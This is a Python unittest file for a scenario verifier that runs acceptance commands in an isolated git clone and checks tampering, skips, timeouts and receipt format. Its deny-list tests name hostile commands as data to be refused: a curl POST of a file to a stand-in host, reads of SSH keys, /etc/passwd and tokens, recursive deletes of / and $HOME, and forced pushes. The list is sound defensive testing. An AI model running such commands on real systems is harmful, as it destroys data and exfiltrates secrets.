"""Tests for darkfactory.verify. Everything runs offline: local temporary git repositories stand in for the remote,
MemoryOps stands in for the board, and scenario commands run in the verifier's own clone."""
import hashlib
import io
import os
import re
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path
from types import SimpleNamespace

from darkfactory import verify
from darkfactory.ops import MemoryOps
from darkfactory.verify import check_command, extract_counts, find_skip, parse_scenario, verify_issue

FIX = Path(__file__).parent / "fixtures" / "verify"
DOCS = Path(__file__).parent.parent / "docs" / "verify.md"
REPO = "Example/Sample"
NUM = 7
KEY = (REPO, NUM)
SCEN = "factory/scenarios/Sample-7"
HAVE_TOOLS = bool(shutil.which("python") and shutil.which("git") and verify._find_shell())


def git(cwd, *args):
    env = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@example.invalid",
           "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@example.invalid"}
    r = subprocess.run(["git", "-c", "core.autocrlf=false", *args], cwd=cwd, env=env, capture_output=True, text=True)
    assert r.returncode == 0, r.stderr
    return r.stdout.strip()


def copy_tree(src: Path, dst: Path):
    dst.mkdir(parents=True, exist_ok=True)
    for p in src.rglob("*"):
        if p.is_file():
            t = dst / p.relative_to(src)
            t.parent.mkdir(parents=True, exist_ok=True)
            shutil.copyfile(p, t)


def make_source(root: Path, impl="impl-good", scenario: Path | None = FIX / "sample" / "scenario",
                drop: tuple[str, ...] = (), scenario_text: str | None = None, impl_dir: Path | None = None):
    """A local repository: base commit, scenario commit (by the 'author'), implementation commit (the pushed one)."""
    src = root / "source"
    src.mkdir()
    git(src, "init", "-q", "-b", "master")
    (src / "README.md").write_text("sample\n")
    git(src, "add", "-A")
    git(src, "commit", "-q", "-m", "base")
    base = git(src, "rev-parse", "HEAD")
    scen_sha = None
    if scenario is not None:
        copy_tree(scenario, src / SCEN)
        for d in drop:
            (src / SCEN / d).unlink()
        if scenario_text is not None:
            (src / SCEN / "scenario.md").write_text(scenario_text, encoding="utf-8", newline="\n")
        git(src, "add", "-A")
        git(src, "commit", "-q", "-m", "Scenario for Example/Sample#7")
        scen_sha = git(src, "rev-parse", "HEAD")
    copy_tree(impl_dir or (FIX / "sample" / impl), src)
    git(src, "add", "-A")
    git(src, "commit", "-q", "-m", "Implement")
    return SimpleNamespace(path=src, base=base, scenario=scen_sha, pushed=git(src, "rev-parse", "HEAD"))


def scenario_comment(s) -> str:
    return f"Scenario: {SCEN}/ at {s.scenario} (base {s.base})"


def table(*rows: str) -> str:
    head = ("# Scenario for Example/Sample#7\n\n- Base revision: 0123456789abcdef0123456789abcdef01234567\n\n"
            "| # | Acceptance item (verbatim) | Command or inspection | Success observation | Negative observation |\n"
            "| --- | --- | --- | --- | --- |\n")
    return head + "\n".join(rows) + "\n\n## Fixtures\n\nNone.\n\n## Gaps\n\nNone\n"


class CountingRunner:
    def __init__(self):
        self.commands = []

    def __call__(self, command, cwd, env, timeout):
        self.commands.append(command)
        return verify.run_command(command, cwd, env, timeout)


def tree_digest(root: Path):
    out = {}
    for p in sorted(root.rglob("*")):
        out[p.relative_to(root).as_posix()] = hashlib.sha256(p.read_bytes()).hexdigest() if p.is_file() else "dir"
    return out


@unittest.skipUnless(HAVE_TOOLS, "needs python, git and a POSIX sh on PATH")
class VerifyTests(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = Path(self._tmp.name)
        self.work = self.root / "work"
        self.ops = MemoryOps(statuses={KEY: "In Review"})

    def run_verify(self, src, comments=(), runner=None, **kw):
        for c in comments:
            self.ops.comment(REPO, NUM, c)
        self.ops.log.clear()
        return verify_issue(REPO, NUM, src.pushed, self.ops, self.work, runner, remote=str(src.path), **kw)

    def writes(self, kind):
        return [e for e in self.ops.log if e[0] == kind]

    # --- acceptance 1: injected failure -------------------------------------------------------------------
    def test_all_rows_pass_leaves_status_in_review(self):
        s = make_source(self.root)
        r = self.run_verify(s, [scenario_comment(s)])
        self.assertEqual(r.outcome, "pass", r.markdown)
        self.assertEqual((r.status, r.status_set), ("In Review", False))
        self.assertEqual([x.result for x in r.rows], ["PASS", "PASS", "PASS"])
        self.assertEqual(len(self.writes("comment")), 1)
        self.assertEqual(self.writes("status"), [])
        self.assertEqual(self.ops.statuses[KEY], "In Review")
        md = r.markdown
        self.assertIn("produced no output", md)
        self.assertIn(f"`{SCEN}/scenario.md` at `{s.scenario}`", md)
        self.assertIn(f"Source revision(s): `{s.pushed}`", md)
        self.assertIn("Base revision: `0123456789abcdef0123456789abcdef01234567`", md)
        self.assertRegex(md, r"Ran 2 tests in [\d.]+s; OK")          # counts copied from the tool output
        self.assertIn('output contains "ok: widget"', md)             # success observation actually seen
        self.assertIn("exit 1", md)                                   # negative observation actually seen
        self.assertIn('output contains "rejected"', md)
        self.assertIn("none applicable", md)

    def test_injected_failure_is_rejected_and_status_moves_back(self):
        s = make_source(self.root, impl="impl-bad")
        r = self.run_verify(s, [scenario_comment(s)])
        self.assertEqual(r.outcome, "fail")
        self.assertEqual((r.status, r.status_set), ("In Progress", True))
        self.assertEqual(self.ops.statuses[KEY], "In Progress")
        self.assertEqual(self.writes("status"), [("status", REPO, NUM, "In Progress")])
        self.assertEqual(len(self.writes("comment")), 1)
        results = {x.id: x.result for x in r.rows}
        self.assertEqual(results, {"S1": "FAIL", "S2": "PASS", "S3": "PASS"})
        s1 = next(x for x in r.rows if x.id == "S1")
        self.assertIn("NOT MET: expected exit 1, got exit 0", s1.negative)
        self.assertIn("NOT MET", self.writes("comment")[0][3])
        self.assertIn("Outcome: In Progress", r.markdown)

    # --- acceptance 2: missing fixture --------------------------------------------------------------------
    def test_missing_fixture_blocks_and_runs_nothing(self):
        s = make_source(self.root, drop=("fixtures/bad.json",))
        runner = CountingRunner()
        r = self.run_verify(s, [scenario_comment(s)], runner)
        self.assertEqual(r.outcome, "blocked")
        self.assertEqual(runner.commands, [])
        self.assertEqual((r.status, r.status_set), ("Blocked", True))
        self.assertEqual(self.writes("status"), [("status", REPO, NUM, "Blocked")])
        body = self.writes("comment")[0][3]
        self.assertTrue(body.startswith("## Blocked on #7"))
        for part in ("**Attempted:**", "**Stopped by:**", "**Needed:**", "State of the work:", "Status set: Blocked."):
            self.assertIn(part, body)
        self.assertIn("missing fixture `fixtures/bad.json`", body)
        self.assertNotIn("PASS", [x.result for x in r.rows])
        self.assertEqual({x.result for x in r.rows}, {"NOT RUN"})
        self.assertIn("## Receipt: Example/Sample#7", body)

    # --- denied commands ----------------------------------------------------------------------------------
    def test_scenario_with_protected_command_is_blocked_not_run(self):
        s = make_source(self.root, scenario=FIX / "denied", scenario_text=(FIX / "denied" / "scenario.md").read_text())
        runner = CountingRunner()
        r = self.run_verify(s, [scenario_comment(s)], runner)
        self.assertEqual(r.outcome, "blocked")
        self.assertEqual(runner.commands, [])
        self.assertEqual(self.ops.statuses[KEY], "Blocked")
        body = self.writes("comment")[0][3]
        self.assertIn("protected git action", body)
        self.assertIn("Denied, not run: S1 `git push origin HEAD:master`", body)

    def test_a_denied_row_stops_every_row_from_running(self):
        text = table("| S1 | ok | `python -c \"print('hi')\"` | `expect exit 0` | none applicable |",
                     "| S2 | bad | `echo x > ../escape.txt` | `expect exit 0` | none applicable |")
        s = make_source(self.root, scenario_text=text)
        runner = CountingRunner()
        r = self.run_verify(s, [scenario_comment(s)], runner)
        self.assertEqual((r.outcome, runner.commands), ("blocked", []))
        self.assertFalse((self.root / "escape.txt").exists())
        self.assertFalse((self.work / "escape.txt").exists())

    # --- tamper -------------------------------------------------------------------------------------------
    def test_scenario_changed_after_recorded_revision_fails_and_is_visible(self):
        s = make_source(self.root)
        scen = s.path / SCEN / "scenario.md"
        scen.write_text(scen.read_text().replace('expect output contains "ok: widget"', 'expect exit 0'), newline="\n")
        git(s.path, "commit", "-q", "-am", "make the check easier")
        s.pushed = git(s.path, "rev-parse", "HEAD")
        runner = CountingRunner()
        r = self.run_verify(s, [scenario_comment(s)], runner)
        self.assertEqual(r.outcome, "fail")
        self.assertEqual(runner.commands, [])
        self.assertEqual(self.ops.statuses[KEY], "In Progress")
        self.assertIn("-| S1 |", r.markdown)                       # the diff is in the receipt
        self.assertIn("changed after its recorded revision", r.markdown)
        self.assertIn(f"git diff {s.scenario} {s.pushed} -- {SCEN}/", r.markdown)

    def test_deleted_scenario_is_tampering_not_a_skip(self):
        s = make_source(self.root)
        git(s.path, "rm", "-q", "-r", SCEN)
        git(s.path, "commit", "-q", "-m", "drop the scenario")
        s.pushed = git(s.path, "rev-parse", "HEAD")
        r = self.run_verify(s, [scenario_comment(s)])
        self.assertEqual(r.outcome, "fail")
        self.assertIn("changed after its recorded revision", r.markdown)

    def test_announced_amendment_is_accepted_and_named(self):
        s = make_source(self.root)
        scen = s.path / SCEN / "scenario.md"
        scen.write_text(scen.read_text() + "\nAmended by the author.\n", newline="\n")
        git(s.path, "commit", "-q", "-am", "Scenario amendment for Example/Sample#7")
        amend = git(s.path, "rev-parse", "HEAD")
        s.pushed = amend
        r = self.run_verify(s, [scenario_comment(s), f"Scenario: {SCEN}/ at {amend} (base {s.base}); amended: reason"])
        self.assertEqual(r.outcome, "pass", r.markdown)
        self.assertIn(f"amendment(s) `{amend}`", r.markdown)
        self.assertIn(f"git diff {amend} {amend}", r.markdown)

    def test_scenario_present_without_recorded_revision_is_blocked(self):
        s = make_source(self.root)
        r = self.run_verify(s, [])
        self.assertEqual(r.outcome, "blocked")
        self.assertIn("cannot be shown unchanged", r.markdown)

    # --- missing scenario and skips -----------------------------------------------------------------------
    def test_no_scenario_and_no_skip_is_blocked(self):
        s = make_source(self.root, scenario=None)
        r = self.run_verify(s, [])
        self.assertEqual((r.outcome, self.ops.statuses[KEY]), ("blocked", "Blocked"))
        self.assertIn("scenario missing", self.writes("comment")[0][3])

    def test_valid_skip_is_marked_skipped_and_its_items_are_run(self):
        s = make_source(self.root, scenario=None, impl_dir=FIX / "skip" / "impl")
        skip = (FIX / "skip" / "skip-comment.md").read_text()
        r = self.run_verify(s, [skip])
        self.assertEqual(r.outcome, "skipped", r.markdown)
        self.assertEqual((r.status, r.status_set), ("In Review", False))
        self.assertEqual(self.writes("status"), [])
        self.assertEqual([x.result for x in r.rows], ["PASS", "PASS"])
        self.assertIn("Scenario: skipped (Rule: documentation-only)", r.markdown)
        self.assertIn("`test -f docs/Thing.md`", r.markdown)

    def test_skipped_item_that_fails_still_fails(self):
        s = make_source(self.root, scenario=None, impl_dir=FIX / "skip" / "impl")
        skip = (FIX / "skip" / "skip-comment.md").read_text().replace("## Purpose", "## Missing heading")
        r = self.run_verify(s, [skip])
        self.assertEqual(r.outcome, "fail")
        self.assertEqual(self.ops.statuses[KEY], "In Progress")

    def test_invalid_skip_is_not_honoured(self):
        s = make_source(self.root, scenario=None, impl_dir=FIX / "skip" / "impl")
        skip = (FIX / "skip" / "skip-comment.md").read_text().replace("documentation-only", "because I said so")
        r = self.run_verify(s, [skip])
        self.assertEqual(r.outcome, "blocked")
        self.assertIn("skip comment is not valid", self.writes("comment")[0][3])

    def test_a_previous_skipped_receipt_is_not_mistaken_for_a_skip_comment(self):
        self.assertIsNone(find_skip("Scenario: skipped (Rule: documentation-only); see the skip comment.\nRule: evidence-only"))

    def test_skip_item_with_protected_command_is_blocked(self):
        s = make_source(self.root, scenario=None, impl_dir=FIX / "skip" / "impl")
        skip = (FIX / "skip" / "skip-comment.md").read_text().replace("`test -f docs/Thing.md`", "`gh release create v1`")
        r = self.run_verify(s, [skip])
        self.assertEqual(r.outcome, "blocked")

    # --- timeout, clone failure ---------------------------------------------------------------------------
    def test_command_timeout_is_a_failure(self):
        text = table("| S1 | slow | `python -c \"import time; time.sleep(30)\"` | `expect exit 0` | none applicable |")
        s = make_source(self.root, scenario_text=text)
        r = self.run_verify(s, [scenario_comment(s)], timeout=2)
        self.assertEqual(r.outcome, "fail")
        self.assertIn("timeout after 2s", r.markdown)
        self.assertIn("timed out", r.rows[0].success)

    def test_unknown_commit_is_blocked(self):
        s = make_source(self.root)
        s.pushed = "f" * 40
        r = self.run_verify(s, [scenario_comment(s)])
        self.assertEqual(r.outcome, "blocked")
        self.assertIn("could not clone and check out", r.markdown)

    # --- acceptance 4: writes nothing outside its own clone -----------------------------------------------
    def test_writes_nothing_outside_the_clone_except_one_comment_and_status(self):
        for impl, outcome in (("impl-good", "pass"), ("impl-bad", "fail")):
            with self.subTest(impl=impl):
                root = self.root / impl
                root.mkdir()
                s = make_source(root, impl=impl)
                sentinel = root / "sentinel"
                (sentinel / "nested").mkdir(parents=True)
                (sentinel / "keep.txt").write_text("keep")
                (sentinel / "nested" / "also.txt").write_text("also")
                before_sentinel, before_source = tree_digest(sentinel), tree_digest(s.path)
                ops = MemoryOps(statuses={KEY: "In Review"})
                ops.comment(REPO, NUM, scenario_comment(s))
                ops.log.clear()
                work = root / "work"
                r = verify_issue(REPO, NUM, s.pushed, ops, work, remote=str(s.path))
                self.assertEqual(r.outcome, outcome)
                self.assertEqual(tree_digest(sentinel), before_sentinel)
                self.assertEqual(tree_digest(s.path), before_source, "the source repository must not change")
                self.assertEqual(list(work.iterdir()), [], "the clone is removed and nothing else is left in work_dir")
                kinds = [e[0] for e in ops.log]
                self.assertEqual(kinds.count("comment"), 1)
                self.assertLessEqual(kinds.count("status"), 1)
                self.assertEqual(set(kinds), {"comment", "status"} if outcome == "fail" else {"comment"})

    def test_keep_clone_leaves_only_the_verifier_clone_in_work_dir(self):
        s = make_source(self.root)
        r = self.run_verify(s, [scenario_comment(s)], keep_clone=True)
        self.assertEqual(len(list(self.work.iterdir())), 1)
        self.assertEqual(r.clone, next(self.work.iterdir()))
        self.assertNotEqual(r.clone, s.path)
        remotes = git(r.clone, "remote")
        self.assertEqual(remotes, "", "origin is removed so nothing can be pushed from the verifier clone")
        self.assertEqual(git(r.clone, "rev-parse", "HEAD"), s.pushed)

    def test_scenario_commands_run_in_the_clone(self):
        text = table("| S1 | where | `pwd` | `expect exit 0` | none applicable |")
        s = make_source(self.root, scenario_text=text)
        r = self.run_verify(s, [scenario_comment(s)], keep_clone=True)
        out = r.commands[0].tail
        self.assertTrue(out.strip().endswith(r.clone.name) or r.clone.name in out, out)

    def test_secret_like_environment_is_not_passed_to_commands(self):
        text = table("| S1 | env | `python -c \"import os; print('PRESENT' if os.environ.get('DF_VERIFY_TEST_TOKEN') else 'ABSENT')\"` "
                     "| `expect output contains \"ABSENT\"` | none applicable |")
        s = make_source(self.root, scenario_text=text)
        os.environ["DF_VERIFY_TEST_TOKEN"] = "x"
        self.addCleanup(os.environ.pop, "DF_VERIFY_TEST_TOKEN", None)
        r = self.run_verify(s, [scenario_comment(s)])
        self.assertEqual(r.outcome, "pass", r.markdown)

    # --- acceptance 3: format -----------------------------------------------------------------------------
    def test_receipt_matches_the_template_layout(self):
        s = make_source(self.root)
        r = self.run_verify(s, [scenario_comment(s)])
        assert_template_layout(self, r.markdown)

    def test_one_comment_is_the_receipt_for_non_blocked_outcomes(self):
        s = make_source(self.root)
        r = self.run_verify(s, [scenario_comment(s)])
        self.assertEqual(self.writes("comment")[0][3], r.markdown)
        self.assertEqual(r.comment, r.markdown)

    # --- CLI ----------------------------------------------------------------------------------------------
    def test_cli_dry_run_prints_the_comment_and_writes_nothing(self):
        s = make_source(self.root)
        self.ops.comment(REPO, NUM, scenario_comment(s))
        self.ops.log.clear()
        buf = io.StringIO()
        code = verify.main([REPO, str(NUM), "--commit", s.pushed, "--remote", str(s.path), "--work-dir", str(self.work),
                            "--dry-run"], ops=self.ops, out=buf)
        self.assertEqual(code, 0)
        self.assertEqual(self.ops.log, [])
        text = buf.getvalue()
        self.assertIn("dry run: this comment would be posted", text)
        self.assertIn("## Receipt: Example/Sample#7", text)
        self.assertIn("outcome: pass", text)

    def test_cli_exit_codes_and_live_status(self):
        s = make_source(self.root, impl="impl-bad")
        self.ops.comment(REPO, NUM, scenario_comment(s))
        buf = io.StringIO()
        code = verify.main([REPO, str(NUM), "--commit", s.pushed, "--remote", str(s.path), "--work-dir", str(self.work)],
                           ops=self.ops, out=buf)
        self.assertEqual(code, 1)
        self.assertEqual(self.ops.statuses[KEY], "In Progress")


def assert_template_layout(tc: unittest.TestCase, md: str):
    """The receipt template's (DARK-FACTORY-SCENARIOS template, form 3) fields, in its order."""
    lines = md.splitlines()
    tc.assertRegex(lines[0], r"^## Receipt: [\w.-]+/[\w.-]+#\d+$")
    order = ["Scenario: ", "Base revision: ", "Tamper check: ", "Where: ",
             "| Command | Exit | Counts (run / failed / errors / skipped) |",
             "| # | Result | Success observation | Negative observation |",
             "Skips and missing fixtures:", "Limitations: ", "Outcome: "]
    pos = -1
    for prefix in order:
        idx = next((i for i, ln in enumerate(lines) if i > pos and ln.startswith(prefix)), None)
        tc.assertIsNotNone(idx, f"missing or out of order: {prefix!r}")
        pos = idx
    tc.assertRegex(md, r"Base revision: .*\. Source revision\(s\): `[0-9a-f]{7,40}`\.")
    for ln in lines:
        if re.match(r"^\| S\d+ \|", ln):
            tc.assertRegex(ln, r"^\| S\d+ \| (PASS|FAIL|NOT RUN|N/A) \|")


class ReceiptDocTests(unittest.TestCase):
    def test_sample_receipt_in_docs_follows_the_template_layout(self):
        text = DOCS.read_text(encoding="utf-8")
        m = re.search(r"````markdown\n(## Receipt: .*?)\n````", text, re.S)
        self.assertIsNotNone(m, "docs/verify.md must carry a sample receipt in a markdown block")
        assert_template_layout(self, m.group(1))
        self.assertNotIn("GuicedEE/", m.group(1), "the sample must not claim a real issue")


class DenyListTests(unittest.TestCase):
    clone = Path(tempfile.gettempdir()) / "df-verify-clone-for-deny-tests"

    DENIED = [
        "git push origin HEAD:master",
        "git -C . push",
        "git push --force",
        "git push -f origin master",
        "echo go && git push",
        "git remote add evil https://example.invalid/x.git",
        "git branch -D master",
        "git filter-repo --path x",
        "gh release create v1.0.0",
        "gh issue comment 5 --body hi",
        "gh api -X POST repos/a/b/issues",
        "gh auth token",
        "gh pr merge 5",
        "mvn -B deploy",
        "mvn release:perform",
        "./mvnw -o clean deploy -DskipTests",
        "gradle publish",
        "npm publish",
        "docker push image",
        "twine upload dist/*",
        "./deploy.ps1",
        "bash deploy-guicednet.py",
        "python publish-guicedee-release.py",
        "sh ./dockerhub-login.sh",
        "rm -rf ..",
        "rm -rf /",
        "rm -rf ../other",
        "rm -rf ~/work",
        "rm -rf $HOME",
        "find . -delete",
        "echo x > ../escape.txt",
        "echo x >> /tmp/escape.txt",
        "cp file ../outside",
        "cat keys/signing.key",
        "cat ~/.ssh/id_rsa",
        "cat .env",
        "echo $GH_TOKEN",
        "printenv",
        "env",
        "curl -X POST https://example.invalid -d @file",
        "scp file host:/x",
        "sh -c 'git push'",
        "bash -c \"rm -rf ..\"",
        "echo $(git push)",
        "echo `git push`",
        "eval git push",
        "sudo anything",
        "xargs rm",
        "powershell -Command Remove-Item x",
        "timeout 5 git push",
        "env FOO=1 git push origin",
        "git tag -d v1",
        "python tool.py --force",
        "cat /etc/passwd",
    ]
    ALLOWED = [
        "python -m unittest discover -s tests -t .",
        "python tool.py $SCENARIO_DIR/fixtures/good.json",
        "test -f docs/tool.md",
        'grep -n "## Usage" docs/tool.md',
        "python -c \"import sys; print('a;b'); sys.exit(0)\"",
        "git log --oneline -3",
        "git diff HEAD~1 -- docs",
        "git status --short",
        "mvn -o -B -ntp verify",
        "mvn -o -B -ntp test -pl module",
        "gh issue view 5 --repo Example/Sample",
        "gh api repos/Example/Sample/issues/5",
        "rm -rf build target",
        "echo hi > out.txt",
        "python script.py 2>&1 | tail -5",
        "python script.py > /dev/null",
        "ls docs && cat docs/tool.md",
        "sed -n '/start/,/end/p' docs/tool.md",
        "npm test",
        "pwd",
    ]

    def test_denied_commands(self):
        for cmd in self.DENIED:
            with self.subTest(cmd=cmd):
                self.assertTrue(check_command(cmd, self.clone), f"should be denied: {cmd}")

    def test_allowed_commands(self):
        for cmd in self.ALLOWED:
            with self.subTest(cmd=cmd):
                self.assertEqual(check_command(cmd, self.clone), [], cmd)

    def test_working_directory_must_stay_in_the_clone(self):
        self.assertEqual(check_command("pwd", self.clone, "sub/dir"), [])
        self.assertTrue(check_command("pwd", self.clone, "../x"))
        self.assertTrue(check_command("pwd", self.clone, "/etc"))

    def test_absolute_path_inside_the_clone_is_allowed(self):
        inside = (self.clone / "docs" / "x.md").as_posix()
        self.assertEqual(check_command(f"cat {inside}", self.clone), [])


class ParseTests(unittest.TestCase):
    def test_sample_scenario_parses(self):
        sc = parse_scenario((FIX / "sample" / "scenario" / "scenario.md").read_text())
        self.assertEqual(sc.problems, [])
        self.assertEqual([r.id for r in sc.rows], ["S1", "S2", "S3"])
        s1 = sc.rows[0]
        self.assertEqual(s1.main.commands, ["python tool.py $SCENARIO_DIR/fixtures/good.json"])
        self.assertEqual([e.kind for e in s1.main.expects], ["exit", "contains"])
        self.assertEqual(s1.negative.commands, ["python tool.py $SCENARIO_DIR/fixtures/bad.json"])
        self.assertEqual([(e.kind, e.arg) for e in s1.negative.expects], [("exit", "1"), ("contains", "rejected")])
        self.assertTrue(sc.rows[1].negative.none_applicable)
        self.assertEqual(sc.rows[2].main.commands, ["test -f docs/tool.md", 'grep -n "## Usage" docs/tool.md'])
        self.assertEqual(sc.fixtures, ["fixtures/good.json", "fixtures/bad.json"])
        self.assertEqual(sc.gaps, [])
        self.assertEqual(sc.header["Base revision"], "0123456789abcdef0123456789abcdef01234567")

    def test_escaped_pipe_and_cwd(self):
        sc = parse_scenario(table("| S1 | x | `echo a \\| wc -l` (cwd: `sub`) | `exit 0` | none applicable |"))
        self.assertEqual(sc.problems, [])
        row = sc.rows[0]
        self.assertEqual(row.main.commands, ["echo a | wc -l"])
        self.assertEqual(row.main.cwd, "sub")
        self.assertEqual(row.main.expects[0].kind, "exit")

    def test_unobservable_rows_are_reported(self):
        sc = parse_scenario(table("| S1 | x | Read the javadoc. | The guarantee is stated. | none applicable |"))
        self.assertEqual(len(sc.problems), 2)
        sc = parse_scenario(table("| S1 | x | `true` | `expect exit 0` | The tool rejects bad input. |"))
        self.assertEqual(len(sc.problems), 1)
        sc = parse_scenario(table("| S1 | x | `true` | `expect banana` | none applicable |"))
        self.assertTrue(any("cannot interpret" in p for p in sc.problems))

    def test_gaps_are_collected(self):
        text = table("| S1 | x | `true` | `exit 0` | none applicable |").replace("## Gaps\n\nNone\n", "## Gaps\n\n- Item 3 has no row.\n")
        self.assertEqual(parse_scenario(text).gaps, ["Item 3 has no row."])

    def test_extract_counts_copies_tool_output(self):
        self.assertEqual(extract_counts("..\nRan 12 tests in 0.5s\n\nOK (skipped=1)\n"), "Ran 12 tests in 0.5s; OK (skipped=1)")
        self.assertEqual(extract_counts("Ran 3 tests in 0.1s\n\nFAILED (failures=1, errors=2)\n"),
                         "Ran 3 tests in 0.1s; FAILED (failures=1, errors=2)")
        self.assertEqual(extract_counts("[INFO] Tests run: 57, Failures: 0, Errors: 0, Skipped: 2\n"),
                         "Tests run: 57, Failures: 0, Errors: 0, Skipped: 2")
        self.assertEqual(extract_counts("===== 4 passed, 1 skipped in 0.2s ====="), "4 passed, 1 skipped in 0.2s")
        self.assertEqual(extract_counts("nothing here"), "not applicable")

    def test_skip_form_is_parsed(self):
        sk = find_skip((FIX / "skip" / "skip-comment.md").read_text())
        self.assertEqual(sk.problems, [])
        self.assertEqual(sk.rule, "documentation-only")
        self.assertEqual([s.commands for _, s in sk.items], [["test -f docs/Thing.md"], ['grep -n "## Purpose" docs/Thing.md']])
        self.assertIsNone(find_skip("Scenario: factory/scenarios/Sample-7/ at abc1234 (base def5678)"))


if __name__ == "__main__":
    unittest.main()
